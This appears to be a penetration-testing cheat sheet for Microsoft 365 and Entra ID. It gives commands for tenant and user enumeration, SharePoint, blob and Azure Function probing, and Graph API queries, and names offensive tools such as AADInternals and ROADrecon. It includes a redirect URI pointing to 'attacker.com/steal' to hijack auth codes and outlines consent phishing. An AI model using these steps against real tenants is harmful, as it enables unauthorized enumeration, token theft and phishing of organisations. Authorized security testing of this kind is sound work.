# Enterprise: Microsoft 365 / Entra ID Security Testing

## Recon

```bash
# Check if target uses M365 / Azure AD
dig TXT target.com | grep -i "ms=\|msonline\|microsoft"
dig MX target.com | grep -i "outlook\|protection.outlook"

# Tenant ID discovery
curl -s "https://login.microsoftonline.com/target.com/.well-known/openid-configuration" | jq '.issuer'
curl -s "https://login.microsoftonline.com/target.com/v2.0/.well-known/openid-configuration" | jq '.token_endpoint'

# OIDC config reveals tenant ID:
# "https://login.microsoftonline.com/{TENANT_ID}/v2.0"

# User enumeration (autologon endpoint)
curl -s -X POST "https://login.microsoftonline.com/common/GetCredentialType" \
  -H "Content-Type: application/json" \
  -d '{"username":"target@target.com","isOtherIdpSupported":true}' | jq '.IfExistsResult'
# 0 = user exists, 1 = user does not exist
```

## OAuth / Azure AD App Vulnerabilities

### Implicit Flow Token Leakage

```
# If app uses implicit flow (response_type=token)
# Access token can leak via Referer header, browser history, URL sharing

https://login.microsoftonline.com/{tenant}/oauth2/v2.0/authorize
  ?client_id=CLIENT_ID
  &response_type=token          ← implicit = access token in URL fragment
  &redirect_uri=https://target.com/callback
  &scope=user.read
```

### Redirect URI Manipulation

```
# If redirect_uri is poorly validated
https://login.microsoftonline.com/{tenant}/oauth2/v2.0/authorize
  ?client_id=CLIENT_ID
  &response_type=code
  &redirect_uri=https://attacker.com/steal   ← hijack auth code
  &scope=user.read
```

### Consent Phishing

```
# Register malicious Azure AD app
# Request overprivileged scopes
# Trick admin into granting consent
# Common if company has misconfigured admin consent policies
```

## SharePoint / OneDrive Testing

```bash
# Common SharePoint URLs
https://target.sharepoint.com
https://target-my.sharepoint.com  (OneDrive)
https://target.sharepoint.com/sites/SITENAME
https://target.sharepoint.com/_layouts/15/

# Test for anonymous access
curl -s "https://target.sharepoint.com/_api/web" -H "Accept: application/json"

# SharePoint REST API
GET https://target.sharepoint.com/_api/web/lists
GET https://target.sharepoint.com/_api/web/lists/getbytitle('Documents')/items

# Check for exposed document libraries
GET https://target.sharepoint.com/sites/SITENAME/_api/web/lists?$filter=Hidden eq false
```

## Microsoft Teams Webhooks

```bash
# If webhook URL is exposed (sometimes in repos or error pages)
# Test by sending a message
curl -X POST "TEAMS_WEBHOOK_URL" \
  -H "Content-Type: application/json" \
  -d '{"text":"ARGUS Security Test — please disregard"}'
```

## Azure Blob Storage Misconfiguration

```bash
# Check for public blobs
# Common URL patterns:
# https://<account>.blob.core.windows.net/<container>/

# Enumerate via DNS
for SUB in target target-backup target-prod target-dev target-data; do
  curl -sI "https://$SUB.blob.core.windows.net/" | head -5
done

# If $web container is public:
https://<account>.blob.core.windows.net/$web/index.html

# Azure Storage Explorer (GUI tool)
# Or via CLI:
az storage container list --account-name TARGET_STORAGE --auth-mode anonymous
```

## Azure Function / API Management Exposure

```bash
# Common endpoints
https://target.azurewebsites.net
https://target.azurewebsites.net/api/function-name
https://TARGET.azure-api.net

# Check for x-functions-key requirement
curl "https://TARGET.azurewebsites.net/api/endpoint"
# If 401: requires function key
# If 200: no auth — test for IDOR, injection, data exposure
```

## Entra ID (Azure AD) User/Group Enumeration

```bash
# Microsoft Graph API (requires auth but rate-limit/overprivilege testing)
# With a valid token (even limited scope), test:
curl "https://graph.microsoft.com/v1.0/users" \
  -H "Authorization: Bearer TOKEN"

# If User.ReadBasic.All or User.Read.All granted:
# May expose all org user accounts, emails, job titles

# Check app permissions
curl "https://graph.microsoft.com/v1.0/applications/APP_ID" \
  -H "Authorization: Bearer TOKEN"
```

## Common Vulnerabilities to Look For

```
1. Misconfigured Conditional Access → MFA bypass from certain IPs
2. Legacy auth protocols (IMAP/POP3/SMTP) enabled → no MFA
3. Azure AD tenant allows external guest access with excessive permissions
4. SharePoint sharing policy too permissive (anyone with link)
5. Azure storage accounts with public read access
6. Azure function apps without authentication
7. OAuth apps with overprivileged scopes approved
8. Admin consent workflow disabled (users can consent to any app)
9. Privileged Identity Management (PIM) not in use → standing admin access
10. External collaboration not restricted → anyone can join Teams
```

## Tools

```bash
# AADInternals (PowerShell) — M365 recon
Import-Module AADInternals
Invoke-AADIntReconAsOutsider -DomainName target.com | Format-Table

# MicroBurst — Azure enumeration
Import-Module MicroBurst.psm1
Invoke-EnumerateAzureBlobs -Base target

# ScoutSuite — multi-cloud audit
python3 scout.py azure --tenant-id TENANT_ID

# ROADrecon — Azure AD reconnaissance (authenticated)
roadrecon gather
roadrecon plugin policies
roadrecon gui
```
